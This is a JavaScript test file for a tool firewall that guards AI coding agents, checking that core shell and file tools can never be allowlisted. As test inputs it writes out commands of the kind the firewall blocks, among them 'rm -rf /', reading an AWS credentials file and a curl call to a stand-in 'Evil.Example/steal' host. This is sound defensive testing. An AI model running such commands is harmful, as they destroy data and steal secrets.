import test from "node:test";
import assert from "node:assert/strict";
import fs from "node:fs";
import os from "node:os";
import path from "node:path";
import vm from "node:vm";
import { fileURLToPath } from "node:url";

import {
  CORE_BUILTIN_TOOL_NAMES,
  isCoreBuiltinTool,
  parsePolicyFile,
  updatePolicyFirewall,
} from "../src/core/policy.mjs";
import { FILE_TOOLS, SHELL_TOOLS } from "../src/firewall/index.mjs";
import { SecurityInvariantError } from "../src/guard/index.mjs";
import { HandoffQueue } from "../src/core/handoff-queue.mjs";
import { createTiaraServer } from "../src/tunnel/server.mjs";

const __dirname = path.dirname(fileURLToPath(import.meta.url));
const UI_PATH = path.resolve(__dirname, "../src/web/index.html");

function makeDummyOrchestrator() {
  const et = new EventTarget();
  return Object.assign(et, {
    listRuns: () => [],
    listWorkflows: () => [],
    getRun: () => null,
    killAll: () => {},
  });
}

function loadFirewallFeedHelpers() {
  const html = fs.readFileSync(UI_PATH, "utf8");
  const start = html.indexOf("const CORE_BUILTIN_TOOL_NAMES = new Set([");
  const end = html.indexOf("const fwModeSelectEl", start);
  assert.ok(start > 0 && end > start, "Expected firewall allow helpers in src/web/index.html");
  const snippet = html.slice(start, end);
  const escapeHtml = (t) =>
    String(t ?? "")
      .replace(/&/g, "&amp;")
      .replace(/</g, "&lt;")
      .replace(/>/g, "&gt;")
      .replace(/"/g, "&quot;")
      .replace(/'/g, "&#39;");
  const elements = {
    firewallFeedList: {
      innerHTML: "",
      querySelectorAll: () => [],
    },
    firewallCountPill: { textContent: "", className: "" },
  };
  const ctx = vm.createContext({
    escapeHtml,
    state: { firewallEvents: [], firewallMode: "smart" },
    $: (id) => elements[id] || null,
  });
  vm.runInContext(snippet, ctx);
  return { html, ctx, elements };
}

test("#205 CORE_BUILTIN_TOOL_NAMES mirrors the firewall engine's core shell/file tool sets", () => {
  const expected = Array.from(new Set([...FILE_TOOLS, ...SHELL_TOOLS])).sort();
  assert.deepEqual([...CORE_BUILTIN_TOOL_NAMES].sort(), expected);
  for (const tool of ["Bash", "Read", "Write", "Edit", "Grep", "Glob", "run_command", "read_file", "write_file", "edit_file"]) {
    assert.equal(isCoreBuiltinTool(tool), true, `expected core tool guard for ${tool}`);
  }
  for (const allowed of ["mcp__safe__ping", "mcp__github__search_issues", "custom_tool"]) {
    assert.equal(isCoreBuiltinTool(allowed), false, `expected non-core tool allowed: ${allowed}`);
  }
});

test("#205 updatePolicyFirewall refuses core built-in tools in allowlist_tools but allows scoped paths, domains, and MCP tools", () => {
  const tmpDir = fs.mkdtempSync(path.join(os.tmpdir(), "tiara-allow-205-"));
  const policyPath = path.join(tmpDir, "policy.yaml");
  try {
    fs.writeFileSync(policyPath, 'firewall:\n  mode: "smart"\n');
    const before = fs.readFileSync(policyPath, "utf8");

    for (const tool of ["Bash", "Read", "Write", "Edit", "Grep", "Glob", "run_command", "read_file", "write_file", "edit_file", "bash"]) {
      assert.throws(
        () => updatePolicyFirewall({ filePath: policyPath, addTool: tool }),
        (err) =>
          err instanceof SecurityInvariantError &&
          err.code === "CORE_TOOL_NOT_ALLOWLISTABLE" &&
          err.statusCode === 400,
        `expected core tool ${tool} to be rejected`,
      );
    }
    assert.equal(fs.readFileSync(policyPath, "utf8"), before, "rejected update must not touch policy file");

    const ok = updatePolicyFirewall({
      filePath: policyPath,
      addPath: "/srv/app/.aws/credentials",
      addDomain: "docs.internal.example",
      addTool: "mcp__safe__ping",
    });
    assert.deepEqual(ok.firewall.allowlist_tools, ["mcp__safe__ping"]);
    assert.deepEqual(ok.firewall.allowlist_paths, ["/srv/app/.aws/credentials"]);
    assert.deepEqual(ok.firewall.allowlist_domains, ["docs.internal.example"]);

    // Removing a core tool from a legacy policy remains allowed so users can clean up.
    const legacy = updatePolicyFirewall({
      filePath: policyPath,
      addTool: "mcp__other__tool",
    });
    assert.ok(legacy.firewall.allowlist_tools.includes("mcp__other__tool"));
    const legacyPolicy = parsePolicyFile(policyPath);
    legacyPolicy.firewall.allowlist_tools.push("Bash");
    fs.writeFileSync(policyPath, JSON.stringify(legacyPolicy, null, 2));
    const removed = updatePolicyFirewall({ filePath: policyPath, removeTool: "Bash" });
    assert.equal(removed.firewall.allowlist_tools.includes("Bash"), false);
  } finally {
    fs.rmSync(tmpDir, { recursive: true, force: true });
  }
});

test("#205 POST /api/firewall/allow rejects core tools and accepts scoped path/domain/MCP tool rules", async () => {
  const tmpDir = fs.mkdtempSync(path.join(os.tmpdir(), "tiara-allow-api-205-"));
  const policyPath = path.join(tmpDir, "policy.yaml");
  const hub = createTiaraServer({
    orchestrator: makeDummyOrchestrator(),
    handoffQueue: new HandoffQueue({ auditLogPath: path.join(tmpDir, "audit.jsonl") }),
    chromeCdpNode: { probe: async () => ({ connected: false, tabs: [] }), close: () => {} },
    host: "127.0.0.1",
    port: 0,
    token: "test-allow-205-token",
    sessionStorePath: path.join(tmpDir, "sessions.json"),
    deviceStorePath: path.join(tmpDir, "devices.json"),
    policyPath,
  });
  const { port } = await hub.start();
  const base = `http://127.0.0.1:${port}`;
  const post = (body) =>
    fetch(`${base}/api/firewall/allow`, {
      method: "POST",
      headers: {
        Authorization: "Bearer test-allow-205-token",
        "Content-Type": "application/json",
      },
      body: JSON.stringify(body),
    });
  try {
    for (const tool of ["Bash", "Read", "Write", "Edit", "Grep", "Glob", "run_command", "read_file", "write_file", "edit_file"]) {
      const res = await post({ kind: "tool", value: tool });
      assert.equal(res.status, 400, `expected 400 for core tool ${tool}`);
      const data = await res.json();
      assert.equal(data.code, "CORE_TOOL_NOT_ALLOWLISTABLE");
    }
    assert.equal(fs.existsSync(policyPath), false, "rejected requests must not create or modify policy file");

    const pathRes = await post({ kind: "path", value: "fixtures/.env" });
    assert.equal(pathRes.status, 200);
    const domainRes = await post({ kind: "domain", value: "api.internal.example" });
    assert.equal(domainRes.status, 200);
    const mcpRes = await post({ kind: "tool", value: "mcp__safe__ping" });
    assert.equal(mcpRes.status, 200);
    const mcpData = await mcpRes.json();
    assert.deepEqual(mcpData.firewall.allowlist_tools, ["mcp__safe__ping"]);

    const removeRes = await post({ kind: "tool", value: "Bash", remove: true });
    assert.equal(removeRes.status, 200);
    assert.equal(parsePolicyFile(policyPath).firewall.allowlist_tools.includes("Bash"), false);
  } finally {
    await hub.stop();
    fs.rmSync(tmpDir, { recursive: true, force: true });
  }
});

test("#205 Web UI inferAllowCandidate proposes scoped path/domain/MCP targets and never core shell/file tools", () => {
  const { ctx } = loadFirewallFeedHelpers();
  const ev = (expr) => vm.runInContext(expr, ctx);

  // Blocked Bash/Read events with no path/domain target: no Always Allow candidate at all.
  assert.equal(
    ev('inferAllowCandidate({ toolName: "Bash", category: "destructive_cli", targetSummary: "sudo reboot" })'),
    null,
  );
  // Bash with a root-only destructive target must not propose "/" as a path allowlist.
  assert.equal(
    ev('inferAllowCandidate({ toolName: "Bash", category: "destructive_cli", targetSummary: "rm -rf /" })'),
    null,
  );

  // secret_file: extract the blocked target path from targetSummary.
  assert.equal(
    ev('JSON.stringify(inferAllowCandidate({ toolName: "Bash", category: "secret_file", targetSummary: "cat /srv/app/.aws/credentials" }))'),
    JSON.stringify({ kind: "path", value: "/srv/app/.aws/credentials" }),
  );

  // attribution.file: strip :line suffixes.
  assert.equal(
    ev('JSON.stringify(inferAllowCandidate({ toolName: "Read", category: "secret_file", attribution: { file: "/srv/app/.aws/credentials:12" } }))'),
    JSON.stringify({ kind: "path", value: "/srv/app/.aws/credentials" }),
  );
  assert.equal(
    ev('JSON.stringify(inferAllowCandidate({ toolName: "Read", category: "tool_poisoning", attribution: { file: "CLAUDE.md:4" } }))'),
    JSON.stringify({ kind: "path", value: "CLAUDE.md" }),
  );

  // Network blocks propose the domain only.
  assert.equal(
    ev('JSON.stringify(inferAllowCandidate({ toolName: "Bash", category: "exfil_network", targetSummary: "curl https://Evil.Example/steal" }))'),
    JSON.stringify({ kind: "domain", value: "evil.example" }),
  );

  // Individual MCP tools remain allowlistable; core built-ins never are.
  assert.equal(
    ev('JSON.stringify(inferAllowCandidate({ toolName: "mcp__safe__ping", attribution: { sourceType: "mcp", tool: "ping" } }))'),
    JSON.stringify({ kind: "tool", value: "mcp__safe__ping" }),
  );
  assert.equal(
    ev('inferAllowCandidate({ toolName: "Bash", attribution: { sourceType: "mcp", tool: "Bash" } })'),
    null,
  );
  assert.equal(
    ev('JSON.stringify(inferAllowCandidate({ toolName: "browser_click" }))'),
    JSON.stringify({ kind: "tool", value: "browser_click" }),
  );
});

test("#205 Web UI firewall feed omits Always Allow for core-tool blocks and shows scoped candidates otherwise", () => {
  const { ctx, elements } = loadFirewallFeedHelpers();
  ctx.state.firewallEvents = [
    {
      id: "ev-bash",
      ruleId: "FW-002",
      agent: "claude-code",
      toolName: "Bash",
      category: "destructive_cli",
      reason: "Destructive CLI command blocked",
      targetSummary: "sudo reboot",
    },
    {
      id: "ev-secret",
      ruleId: "SEC-001",
      agent: "claude-code",
      toolName: "Read",
      category: "secret_file",
      reason: "Secret file blocked",
      targetSummary: "",
      attribution: { file: "/srv/app/.aws/credentials:3" },
    },
  ];
  vm.runInContext("renderFirewallFeed()", ctx);
  const out = elements.firewallFeedList.innerHTML;

  const bashCard = out.slice(out.indexOf('data-fw-id="ev-bash"'), out.indexOf('data-fw-id="ev-secret"'));
  assert.ok(bashCard.includes("fw-keep-btn"));
  assert.equal(bashCard.includes("fw-allow-btn"), false, "core Bash block must not offer Always Allow");
  assert.equal(bashCard.includes('data-allow-kind="tool"'), false);

  const secretCard = out.slice(out.indexOf('data-fw-id="ev-secret"'));
  assert.ok(secretCard.includes('data-allow-kind="path"'));
  assert.ok(secretCard.includes('data-allow-val="/srv/app/.aws/credentials"'));
});
